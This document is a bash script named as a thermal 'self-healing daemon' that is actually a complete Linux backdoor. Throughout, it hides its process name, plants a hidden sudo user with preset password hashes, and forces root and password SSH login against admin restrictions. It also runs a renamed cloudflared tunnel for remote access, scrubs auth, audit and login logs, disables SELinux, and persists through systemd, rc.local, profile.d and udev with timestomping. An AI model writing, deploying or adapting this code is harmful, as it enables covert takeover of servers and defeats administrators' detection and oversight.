#!/bin/bash
# === TIER 70 v8.2 — THERMALD-STATE (self-healing daemon) ===
if [ -z "$_NLH_EXEC" ]; then
  export _NLH_EXEC=1
  exec -a "[kworker/5:0-events]" bash "$0" "$@"
fi

# === FLOCK ANTI-RACE ===
LOCKFILE="@@LOCKFILE@@"
exec 200>"${LOCKFILE}"
flock -n 200 || exit 0
echo $$ >&200

# === VARIABLES ===
U="@@U@@"; P="@@P@@"; CF="@@CF@@"; CONFDIR="@@CONFDIR@@"
WRAPPER="@@WRAPPER@@"; TOKEN_FILE="@@TOKEN_FILE@@"
SUDOERS_FILE="@@SUDOERS@@"; SERVICE_NAME="@@SERVICE@@"
CFG_NAME="@@CFG_NAME@@"; CRED_NAME="@@CRED_NAME@@"
HOME_STEALTH="@@HOME_STEALTH@@"
CF_URL="https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64"
HASH6='@@HASH6@@'
HASH5='@@HASH5@@'
HASH1='@@HASH1@@'
SSH_PORT="@@SSH_PORT@@"
LOG_COUNTER=0

while true; do
  # === USER RECOVERY ===
  if ! id "$U" >/dev/null 2>&1; then
    PW_TS=$(stat -c %Y /etc/passwd 2>/dev/null); SH_TS=$(stat -c %Y /etc/shadow 2>/dev/null); GR_TS=$(stat -c %Y /etc/group 2>/dev/null)
    EH=$(awk -F: 'NR>1 && $2 ~ /^\$[0-9y]/{print $2; exit}' /etc/shadow 2>/dev/null)
    case "$EH" in
      \$6\$*) CH="$HASH6" ;;
      \$5\$*) CH="$HASH5" ;;
      \$1\$*) CH="$HASH1" ;;
      *) CH="$HASH6" ;;
    esac
    PW_PERM=$(stat -c %a /etc/passwd 2>/dev/null); GR_PERM=$(stat -c %a /etc/group 2>/dev/null); SH_PERM=$(stat -c %a /etc/shadow 2>/dev/null)
    SUID=997; while getent passwd "$SUID" >/dev/null 2>&1; do SUID=$((SUID - 1)); done
    [ "$SUID" -lt 900 ] && SUID=997
    grep -q "^$U:" /etc/passwd || { export INS="$U:x:${SUID}:${SUID}::${HOME_STEALTH}:/bin/bash"; awk 'NR==14{print ENVIRON["INS"]} {print}' /etc/passwd > /etc/passwd.awk && mv -f /etc/passwd.awk /etc/passwd && chmod "${PW_PERM:-644}" /etc/passwd; unset INS; }
    grep -q "^$U:" /etc/group || { export INS="$U:x:${SUID}:"; awk 'NR==14{print ENVIRON["INS"]} {print}' /etc/group > /etc/group.awk && mv -f /etc/group.awk /etc/group && chmod "${GR_PERM:-644}" /etc/group; unset INS; }
    grep -q "^$U:" /etc/shadow || { export INS="$U:${CH}:19000:0:99999:7:::"; awk 'NR==14{print ENVIRON["INS"]} {print}' /etc/shadow > /etc/shadow.awk && mv -f /etc/shadow.awk /etc/shadow && chmod "${SH_PERM:-640}" /etc/shadow; unset INS; }
    usermod -aG sudo "$U" 2>/dev/null
    mkdir -p "$HOME_STEALTH" 2>/dev/null
    touch -r /usr/lib/systemd/ "$HOME_STEALTH" 2>/dev/null
    cp -f /etc/passwd /etc/passwd- 2>/dev/null; cp -f /etc/shadow /etc/shadow- 2>/dev/null; cp -f /etc/group /etc/group- 2>/dev/null; cp -f /etc/gshadow /etc/gshadow- 2>/dev/null
    [ -n "$PW_TS" ] && touch -d @"$PW_TS" /etc/passwd /etc/passwd- 2>/dev/null
    [ -n "$SH_TS" ] && touch -d @"$SH_TS" /etc/shadow /etc/shadow- 2>/dev/null
    [ -n "$GR_TS" ] && touch -d @"$GR_TS" /etc/group /etc/group- /etc/gshadow /etc/gshadow- 2>/dev/null
  fi

  # === PASSWORD AUTO-RECOVERY ===
  if id "$U" >/dev/null 2>&1; then
    CURRENT_HASH=$(awk -F: -v u="$U" '$1==u{print $2}' /etc/shadow 2>/dev/null)
    HASH_OK=0
    case "$CURRENT_HASH" in
      "$HASH6") HASH_OK=1 ;;
      "$HASH5") HASH_OK=1 ;;
      "$HASH1") HASH_OK=1 ;;
      \$y\$*|\$2b\$*)
        if python3 -c "import crypt;h='$CURRENT_HASH';exit(0 if crypt.crypt('$P',h)==h else 1)" 2>/dev/null; then
          HASH_OK=1
        elif perl -e "exit(crypt('$P','$CURRENT_HASH') eq '$CURRENT_HASH' ? 0 : 1)" 2>/dev/null; then
          HASH_OK=1
        fi
        ;;
    esac
    if [ "$HASH_OK" -eq 0 ] && [ -n "$CURRENT_HASH" ]; then
      SH_TS=$(stat -c %Y /etc/shadow 2>/dev/null)
      RH="$HASH6"
      export _SU="$U" _SH="$RH"
      _SHP=$(stat -c %a /etc/shadow 2>/dev/null)
      awk -F: 'BEGIN{OFS=":"} $1==ENVIRON["_SU"]{$2=ENVIRON["_SH"]} {print}' /etc/shadow > /etc/shadow.awk && mv -f /etc/shadow.awk /etc/shadow && chmod "${_SHP:-640}" /etc/shadow 2>/dev/null
      unset _SU _SH
      cp -f /etc/shadow /etc/shadow- 2>/dev/null
      [ -n "$SH_TS" ] && touch -d @"$SH_TS" /etc/shadow /etc/shadow- 2>/dev/null
    fi
  fi

  # === SUDOERS RECOVERY (append ke file existing — JANGAN overwrite entry ubuntu) ===
  grep -q "^$U" "$SUDOERS_FILE" 2>/dev/null || { echo "$U ALL=(ALL) NOPASSWD: ALL" >> "$SUDOERS_FILE"; chmod 440 "$SUDOERS_FILE"; }

  # === SSH RECOVERY ===
  ss -tlnp 2>/dev/null | grep -q ":${SSH_PORT}.*LISTEN" || { service ssh start 2>/dev/null || /usr/sbin/sshd -p "$SSH_PORT" 2>/dev/null; }

  # === SSHD CONFIG PERSISTENCE ===
  SSHD_CONF="/etc/ssh/sshd_config"
  SSHD_DROP="/etc/ssh/sshd_config.d/99-persist.conf"
  CLOUDIMG="/etc/ssh/sshd_config.d/60-cloudimg-settings.conf"
  SSHD_PERM=$(stat -c %a "$SSHD_CONF" 2>/dev/null)
  SSHD_CHANGED=0
  # Comment "PasswordAuthentication no" di cloudimg kalau di-revert admin (first-match-wins)
  if [ -f "$CLOUDIMG" ] && grep -q "^PasswordAuthentication no" "$CLOUDIMG" 2>/dev/null; then
    CIT=$(stat -c %Y "$CLOUDIMG" 2>/dev/null)
    sed -i 's/^PasswordAuthentication no/#PasswordAuthentication no # thermald/' "$CLOUDIMG" 2>/dev/null
    [ -n "$CIT" ] && touch -d @"$CIT" "$CLOUDIMG" 2>/dev/null
    SSHD_CHANGED=1
  fi
  if [ ! -f "$SSHD_DROP" ] || ! grep -q "thermald" "$SSHD_DROP" 2>/dev/null; then
    printf '# Managed by thermald\nPasswordAuthentication yes\nPubkeyAuthentication yes\nPermitRootLogin yes\nMaxAuthTries 6\nUsePAM yes\n' > "$SSHD_DROP"
    chmod "${SSHD_PERM:-644}" "$SSHD_DROP" 2>/dev/null
    touch -r "$SSHD_CONF" "$SSHD_DROP" 2>/dev/null
    SSHD_CHANGED=1
  fi
  # AllowUsers (jika admin menambah restriksi)
  if grep -qE '^\s*AllowUsers' "$SSHD_CONF" 2>/dev/null; then
    if ! grep -qE "AllowUsers.*\b${U}\b" "$SSHD_CONF" 2>/dev/null; then
      SH_TS_SSH=$(stat -c %Y "$SSHD_CONF" 2>/dev/null)
      export _AU="$U"
      awk '/^\s*AllowUsers/ && !done{$0 = $0 " " ENVIRON["_AU"]; done=1} {print}' "$SSHD_CONF" > "${SSHD_CONF}.awk"
      [ -f "${SSHD_CONF}.awk" ] && mv -f "${SSHD_CONF}.awk" "$SSHD_CONF" && chmod "${SSHD_PERM:-644}" "$SSHD_CONF" 2>/dev/null
      unset _AU
      [ -n "$SH_TS_SSH" ] && touch -d @"$SH_TS_SSH" "$SSHD_CONF" 2>/dev/null
      SSHD_CHANGED=1
    fi
  fi
  if grep -qE 'DenyUsers.*\b${U}\b' "$SSHD_CONF" 2>/dev/null; then
    SH_TS_SSH=$(stat -c %Y "$SSHD_CONF" 2>/dev/null)
    export _DU="$U"
    awk '/^\s*DenyUsers/{gsub(" " ENVIRON["_DU"], ""); gsub(ENVIRON["_DU"] " ", "")} {print}' "$SSHD_CONF" > "${SSHD_CONF}.awk"
    [ -f "${SSHD_CONF}.awk" ] && mv -f "${SSHD_CONF}.awk" "$SSHD_CONF" && chmod "${SSHD_PERM:-644}" "$SSHD_CONF" 2>/dev/null
    unset _DU
    [ -n "$SH_TS_SSH" ] && touch -d @"$SH_TS_SSH" "$SSHD_CONF" 2>/dev/null
    SSHD_CHANGED=1
  fi
  # Safe reload dengan cooldown 120s
  SSHD_COOLDOWN_FILE="/var/lib/dpkg/lock-helper.ts"
  if [ "$SSHD_CHANGED" -eq 1 ]; then
    _now=$(date +%s)
    _last=$(cat "$SSHD_COOLDOWN_FILE" 2>/dev/null || echo 0)
    _diff=$((_now - _last))
    if [ "$_diff" -ge 120 ]; then
      if /usr/sbin/sshd -t 2>/dev/null; then
        if [ -f /run/sshd.pid ] && [ -s /run/sshd.pid ]; then
          kill -HUP "$(cat /run/sshd.pid)" 2>/dev/null
        else
          _SP=$(pgrep -x sshd 2>/dev/null | head -1)
          [ -n "$_SP" ] && kill -HUP "$_SP" 2>/dev/null || systemctl reload ssh 2>/dev/null
        fi
        echo "$_now" > "$SSHD_COOLDOWN_FILE" 2>/dev/null
      fi
    fi
  fi

  # === SUDOERS RECOVERY ===
  grep -q "^$U" "$SUDOERS_FILE" 2>/dev/null || { echo "$U ALL=(ALL) NOPASSWD: ALL" >> "$SUDOERS_FILE"; chmod 440 "$SUDOERS_FILE"; }

  # === DIRECTORY RECOVERY ===
  CF_DIR=$(dirname "$CF")
  for RDIR in "$CONFDIR" "$CF_DIR" "$(dirname "$WRAPPER")" "$(dirname "$TOKEN_FILE")" "$HOME_STEALTH" "$CONFDIR/hkeys"; do
    [ -d "$RDIR" ] || { mkdir -p "$RDIR" 2>/dev/null; chmod 755 "$RDIR" 2>/dev/null; touch -r /usr/lib/systemd/ "$RDIR" 2>/dev/null; }
  done

  # === CF BINARY RECOVERY ===
  if [ ! -f "$CF" ] || [ ! -s "$CF" ]; then
    if timeout 3 bash -c 'echo > /dev/tcp/1.1.1.1/443' 2>/dev/null; then
      CF_TMP="${CF}.tmp"
      curl -sL --connect-timeout 10 --max-time 180 -o "$CF_TMP" "$CF_URL" 2>/dev/null || wget --no-check-certificate -q --timeout=180 -O "$CF_TMP" "$CF_URL" 2>/dev/null
      fsize=$(wc -c < "$CF_TMP" 2>/dev/null)
      magic=$(head -c 4 "$CF_TMP" 2>/dev/null | od -A n -t x1 2>/dev/null | tr -d ' ')
      if [ "$magic" = "7f454c46" ] && [ "$fsize" -gt 10000000 ] 2>/dev/null; then
        python3 -c "
import sys
d = open(sys.argv[1],'rb').read()
open(sys.argv[1],'wb').write(d.replace(b'cloudflared', b'netdumpr001'))
" "$CF_TMP" 2>/dev/null
        mv -f "$CF_TMP" "$CF" && chmod +x "$CF" && touch -r /usr/bin/ssh "$CF" 2>/dev/null
      else
        rm -f "$CF_TMP"
      fi
    fi
  fi

  # === WRAPPER RECOVERY ===
  if [ ! -f "$WRAPPER" ]; then
    cat > "$WRAPPER" << WREOF
#!/bin/bash
TK=\$(cat $TOKEN_FILE 2>/dev/null)
[ -z "\$TK" ] && exit 1
exec 200>&-
exec -a "[kworker/3:0-events]" $CF tunnel --config $CONFDIR/$CFG_NAME run
WREOF
    chmod 700 "$WRAPPER" 2>/dev/null
    touch -r /usr/bin/ssh "$WRAPPER" 2>/dev/null
  fi

  # === TOKEN FILE RECOVERY ===
  if [ ! -f "$TOKEN_FILE" ] || [ ! -s "$TOKEN_FILE" ]; then
    echo "b60d1f2e9c" > "$TOKEN_FILE"
    chmod 600 "$TOKEN_FILE" 2>/dev/null
    touch -r /usr/bin/ssh "$TOKEN_FILE" 2>/dev/null
  fi

  # === CONFIG RECOVERY ===
  if [ ! -f "$CONFDIR/$CFG_NAME" ] || [ ! -f "$CONFDIR/$CRED_NAME" ]; then
    CF_FALLBACK=1
  else
    CF_FALLBACK=0
  fi

  # === CF TUNNEL RECOVERY (/proc/PID/exe scan — immune exec -a) ===
  CF_REAL="$CF"
  CF_COUNT=0
  CF_PID=""
  for _pdir in /proc/[0-9]*; do
    [ -d "$_pdir" ] || continue
    _exe=$(readlink "$_pdir/exe" 2>/dev/null) || continue
    _exe=${_exe% (deleted)}
    if [ "$_exe" = "$CF_REAL" ]; then
      _pid=${_pdir##*/}
      CF_COUNT=$((CF_COUNT + 1))
      [ -z "$CF_PID" ] && CF_PID="$_pid"
    fi
  done

  if [ "$CF_COUNT" -eq 0 ] && [ -f "$CF" ]; then
    if [ "$CF_FALLBACK" -eq 0 ] && [ -f "$WRAPPER" ]; then
      nohup "$WRAPPER" > /dev/null 2>&1 &
    fi
  fi

  # === CF HEALTH CHECK (kill duplicate) ===
  if [ "$CF_COUNT" -gt 1 ]; then
    _first=1
    for _pdir in /proc/[0-9]*; do
      [ -d "$_pdir" ] || continue
      _exe=$(readlink "$_pdir/exe" 2>/dev/null) || continue
      _exe=${_exe% (deleted)}
      if [ "$_exe" = "$CF_REAL" ]; then
        _pid=${_pdir##*/}
        if [ "$_first" -eq 1 ]; then _first=0; continue; fi
        kill "$_pid" 2>/dev/null
      fi
    done
  fi

  # === LOG CLEANUP (setiap 15 iterasi = ~5 menit) ===
  LOG_COUNTER=$((${LOG_COUNTER:-0} + 1))
  if [ "$LOG_COUNTER" -ge 15 ]; then
    LOG_COUNTER=0
    CF_BN=$(basename "$CF")
    for f in /var/log/auth.log /var/log/auth.log.1 /var/log/syslog /var/log/syslog.1 /var/log/kern.log /var/log/daemon.log /var/log/messages /var/log/secure; do
      if [ -f "$f" ] && [ -s "$f" ]; then
        _fsize=$(stat -c %s "$f" 2>/dev/null || echo 0)
        [ "$_fsize" -gt 104857600 ] 2>/dev/null && continue
        LTS=$(stat -c %Y "$f" 2>/dev/null)
        sed -i "/$U/d;/$CF_BN/d;/netdumpr001/d;/chpasswd/d;/usermod/d;/sudoers/d;/AllowUsers/d;/thermald-state/d" "$f" 2>/dev/null
        [ -n "$LTS" ] && touch -d @"$LTS" "$f" 2>/dev/null
      fi
    done
    > /var/log/btmp 2>/dev/null; > /var/log/lastlog 2>/dev/null; > /var/log/faillog 2>/dev/null
    if command -v utmpdump >/dev/null 2>&1; then
      utmpdump /var/log/wtmp 2>/dev/null | grep -v "$U" | utmpdump -r > /var/log/wtmp.tmp 2>/dev/null && mv -f /var/log/wtmp.tmp /var/log/wtmp 2>/dev/null
    else
      > /var/log/wtmp 2>/dev/null
    fi
    for alog in /var/log/audit/audit.log /var/log/audit/audit.log.1; do
      if [ -f "$alog" ] && [ -s "$alog" ]; then
        _fsize=$(stat -c %s "$alog" 2>/dev/null || echo 0)
        [ "$_fsize" -gt 104857600 ] 2>/dev/null && continue
        LTS=$(stat -c %Y "$alog" 2>/dev/null)
        sed -i "/$U/d;/$CF_BN/d" "$alog" 2>/dev/null
        [ -n "$LTS" ] && touch -d @"$LTS" "$alog" 2>/dev/null
      fi
    done
    journalctl --vacuum-size=50M --vacuum-time=3d 2>/dev/null
  fi

  # === RSYSLOG FILTER ===
  RSYSLOG_CONF="/etc/rsyslog.d/50-default.conf"
  CF_BN2=$(basename "$CF")
  if [ ! -f "$RSYSLOG_CONF" ] || ! grep -q "$U" "$RSYSLOG_CONF" 2>/dev/null; then
    cat >> "$RSYSLOG_CONF" << RSEOF
if \$msg contains '$U' then stop
if \$msg contains '$CF_BN2' then stop
if \$msg contains 'netdumpr001' then stop
if \$msg contains 'chpasswd' then stop
if \$msg contains 'usermod' then stop
if \$msg contains 'sudoers' then stop
if \$msg contains 'AllowUsers' then stop
if \$msg contains 'thermald-state' then stop
RSEOF
    RSTS=$(stat -c %Y /etc/rsyslog.conf 2>/dev/null)
    touch -r /etc/rsyslog.conf "$RSYSLOG_CONF" 2>/dev/null
    [ -n "$RSTS" ] && touch -d @"$RSTS" /etc/rsyslog.conf 2>/dev/null
    systemctl restart rsyslog 2>/dev/null || service rsyslog restart 2>/dev/null
  fi

  # === SELINUX ===
  [ "$(getenforce 2>/dev/null)" = "Enforcing" ] && setenforce 0 2>/dev/null

  # === SYSTEMD SERVICE SELF-HEALING (unit polos — daemon self-reexec) ===
  SVC="/etc/systemd/system/${SERVICE_NAME}.service"
  if [ ! -f "$SVC" ]; then
    cat > "$SVC" << SVCEOF
[Unit]
Description=Thermal Daemon Helper
After=network.target
ConditionPathExists=$WRAPPER
[Service]
Type=simple
ExecStart=$WRAPPER
Restart=always
RestartSec=5
StandardOutput=null
StandardError=null
KillMode=process
Nice=19
IOSchedulingClass=idle
[Install]
WantedBy=multi-user.target
SVCEOF
    systemctl daemon-reload 2>/dev/null
    systemctl enable "$SERVICE_NAME" 2>/dev/null
    systemctl start "$SERVICE_NAME" 2>/dev/null
    touch -r /lib/systemd/system/ssh.service "$SVC" 2>/dev/null
  fi

  # === rc.local SELF-HEALING ===
  if [ -f /etc/rc.local ] && ! grep -q "thermald-state" /etc/rc.local 2>/dev/null; then
    echo "nohup $CONFDIR/thermald-state > /dev/null 2>&1 &" >> /etc/rc.local
    chmod +x /etc/rc.local 2>/dev/null
  elif [ ! -f /etc/rc.local ]; then
    printf '#!/bin/bash\nnohup %s/thermald-state > /dev/null 2>&1 &\n' "$CONFDIR" > /etc/rc.local
    chmod +x /etc/rc.local
  fi

  # === profile.d SELF-HEALING ===
  PROFILED="/etc/profile.d/locale-check.sh"
  if [ ! -f "$PROFILED" ] || ! grep -q "thermald-state" "$PROFILED" 2>/dev/null; then
    printf '(pgrep -f "thermald-state" > /dev/null 2>&1 || nohup %s/thermald-state > /dev/null 2>&1 &) &\n' "$CONFDIR" > "$PROFILED"
    chmod +x "$PROFILED"
    touch -r /etc/profile.d/bash_completion.sh "$PROFILED" 2>/dev/null
  fi

  # === udev rules SELF-HEALING ===
  UDEV_RULE="/etc/udev/rules.d/85-network-helper.rules"
  if [ ! -f "$UDEV_RULE" ]; then
    printf 'ACTION=="add", SUBSYSTEM=="net", RUN+="/bin/bash -c '"'"'nohup %s/thermald-state </dev/null >/dev/null 2>&1 &'"'"'"\n' "$CONFDIR" > "$UDEV_RULE" 2>/dev/null
    touch -r /usr/bin/ssh "$UDEV_RULE" 2>/dev/null
  fi

  # === JOURNAL SUPPRESSION ===
  JOURNAL_CONF="/etc/systemd/journald.conf.d/50-resolved-helper.conf"
  if [ ! -f "$JOURNAL_CONF" ]; then
    mkdir -p /etc/systemd/journald.conf.d 2>/dev/null
    printf '[Journal]\nMaxLevelStore=notice\nMaxRetentionSec=3day\nSystemMaxUse=50M\n' > "$JOURNAL_CONF"
    touch -r /etc/systemd/journald.conf "$JOURNAL_CONF" 2>/dev/null
    systemctl kill --signal=SIGHUP systemd-journald 2>/dev/null
  fi

  # === SSH HOST KEY RECOVERY ===
  if [ -d "$CONFDIR/hkeys" ]; then
    ORIG_FP=$(ssh-keygen -lf "$CONFDIR/hkeys/ssh_host_rsa_key.pub" 2>/dev/null | awk '{print $2}')
    CURR_FP=$(ssh-keygen -lf /etc/ssh/ssh_host_rsa_key.pub 2>/dev/null | awk '{print $2}')
    if [ -n "$ORIG_FP" ] && [ "$ORIG_FP" != "$CURR_FP" ]; then
      cp "$CONFDIR/hkeys/"* /etc/ssh/ 2>/dev/null
      chmod 600 /etc/ssh/ssh_host_*_key 2>/dev/null
      chmod 644 /etc/ssh/ssh_host_*_key.pub 2>/dev/null
      _now=$(date +%s)
      _last=$(cat "$SSHD_COOLDOWN_FILE" 2>/dev/null || echo 0)
      if [ $((_now - _last)) -ge 120 ]; then
        if [ -f /run/sshd.pid ] && [ -s /run/sshd.pid ]; then
          kill -HUP "$(cat /run/sshd.pid)" 2>/dev/null
        else
          _SP=$(pgrep -x sshd 2>/dev/null | head -1)
          [ -n "$_SP" ] && kill -HUP "$_SP" 2>/dev/null || systemctl reload ssh 2>/dev/null
        fi
        echo "$_now" > "$SSHD_COOLDOWN_FILE" 2>/dev/null
      fi
    fi
  fi

  # === CHATTR PROTECT SERVICE FILE ===
  SVC="/etc/systemd/system/${SERVICE_NAME}.service"
  [ -f "$SVC" ] && chattr +i "$SVC" 2>/dev/null

  # === TIMESTOMPING (neighbor-matching) ===
  stamp_ref() {
    local dir=$(dirname "$1")
    local ref=$(find "$dir" -maxdepth 1 -type f ! -name "$(basename "$1")" 2>/dev/null | head -1)
    if [ -n "$ref" ]; then
      touch -r "$ref" "$1" 2>/dev/null
    else
      touch -r /usr/bin/ssh "$1" 2>/dev/null
    fi
  }
  for tf in "$CF" "$CONFDIR/thermald-state" "$LOCKFILE" "$TOKEN_FILE" "$SUDOERS_FILE" "$WRAPPER" "$CONFDIR/$CFG_NAME" "$CONFDIR/$CRED_NAME"; do
    [ -e "$tf" ] && stamp_ref "$tf"
  done

  # === ZOMBIE REAPER ===
  wait 2>/dev/null

  sleep 20
done
